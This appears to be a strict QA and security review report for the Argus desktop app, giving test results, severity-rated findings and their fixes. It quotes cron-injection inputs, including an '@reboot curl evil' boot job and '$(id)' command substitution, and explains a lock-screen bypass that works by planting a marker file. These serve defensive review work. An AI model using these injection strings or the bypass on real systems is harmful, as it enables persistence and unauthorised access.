# Strict QA pass, 2026-12-10 (branch argus/qa-strict, based on argus/desktop-dev @ 173077fa)

Scope: only what docs/qa/desktop-dev did not already cover. Items in that report are not repeated here.

## Real runs (linux/arm64, Go 1.26.12, WebKitGTK 4.1 headers)
| Check | Result |
|---|---|
| `go build ./...` | pass |
| `go vet ./...` | clean |
| `go test -count=1 ./...` (ci/run-tests.sh) | all packages pass |
| `go test -race ./...` | 11 DATA RACE reports in 7 tests, all already triaged as R1-R7 in findings-gocore.md (MCP double Wait is the only production one) |
| gofmt | 2 test files unformatted: handoff_cli_test.go, pure_heldout_test.go (fails run-tests.sh) |
| node checks under ci/ (jsdom) | all pass except the known design.test.js (4) and specs.test.js (2 + crash) |
| cloud worker: `tsc --noEmit`, `vitest run` | clean; 81/81 tests |
| committed-secret scan (AWS, OpenAI, GitHub, GitLab, Slack, Google keys, private keys) | none found |

## New findings
| ID | Sev | Where | What | Status |
|---|---|---|---|---|
| QS-01 | S1 | internal/biolock/guard.go NewGuard | Lock-screen bypass in presence-only mode (macOS builds without the keychain entitlement). When the platform prompt reports unavailable, the lock was switched off and the plain session token handed over with no prompt. Planting the tripwire marker `~/.argus/desktop/biolock.calling` and restarting Argus does exactly that, so anyone at an unlocked computer gets past the lock. | Fixed: the plain session is signed out instead. Tests TestPresenceOnlyUnavailableSignsOutInsteadOfUnlocking and TestTripwireMarkerCannotBypassPresenceLock fail on desktop-dev and pass here. |
| QS-02 | S2 | internal/sched/sched.go parse | Any five words were accepted as a "cron line" and written to the crontab as-is: `when="@reboot curl evil sh x"` installs a job that runs `curl evil sh x ...` at every boot, disguised as a schedule. Also `0 9 * * $(id)` and `* * * * *;touch` were accepted. | Fixed: each of the five fields must be a cron time field. |
| QS-03 | S3 | internal/sched/sched.go parse | `every 90m` became `*/90 * * * *` (cron runs it hourly, Task Scheduler every 90 min); `every 25h` wrote an invalid crontab step. | Fixed: minutes >= 60 must be whole hours (converted), hours must be < 24. |
| QS-04 | S3 | internal/connect/mcp.go dialStdio | Local MCP servers inherit Argus's whole environment when they have env set (and all of it otherwise). No secrets are in Argus's env today, so this is hardening only. | Open (after launch). |
| QS-05 | S2 | cloud/src/password.ts setPassword | An account created with Google/GitHub could have a password added with only a session (no 2FA), and other sessions were not ended. A stolen session became a permanent password login past 2FA. | Fixed (second commit): with 2FA on, the first password needs an app/recovery code or an emailed code (`/v1/auth/2fa/email/send` purpose `password`); setting a password always ends the other sessions. test/qastrict.test.ts fails before, passes after; 83/83. |
| QS-06 | S3 | internal/keystore/sync.go Merge | Newest timestamp wins per provider; a device with its clock far ahead wins every later sync until its time passes. | Open (after launch): clamp remote `t` to server time. |

## Second round (fixes for items reported earlier but not patched on any branch)
| ID | Was | Fix |
|---|---|---|
| R1 | findings-gocore.md R1: internal/connect/mcp.go called `cmd.Wait()` twice (race, fails TestMCPConfigStdioEnv under -race) | The stdout reader is the only caller of Wait; Close waits on its `exited` channel, kills after 2 s, and never hangs on a grandchild holding stdout. `go test -race -count=3 ./internal/connect` clean. |
| SEC-06a | findings-security.md SEC-06(a): pairing server on :7377 answers any interface | `pairPeerGuard` refuses peers outside private, link-local, loopback and Tailscale/CGNAT ranges before any handler runs. Still listens on all interfaces so a new Wi-Fi/Tailscale address works. pair_peer_test.go. |
| QS-05 | above | above |

## Reviewed, nothing found
keystore file store (0600, temp+rename), key-sync AES-GCM (random nonce, AAD, length checks; documented as not end-to-end), biolock seal/open crypto, file-tool symlink containment (realPath on both sides), MCP SSE endpoint origin check, cloud 2FA/TOTP/reset flows.

## Still not reviewed
browser_native_* bridges, trace export redaction, internal/bgrun.
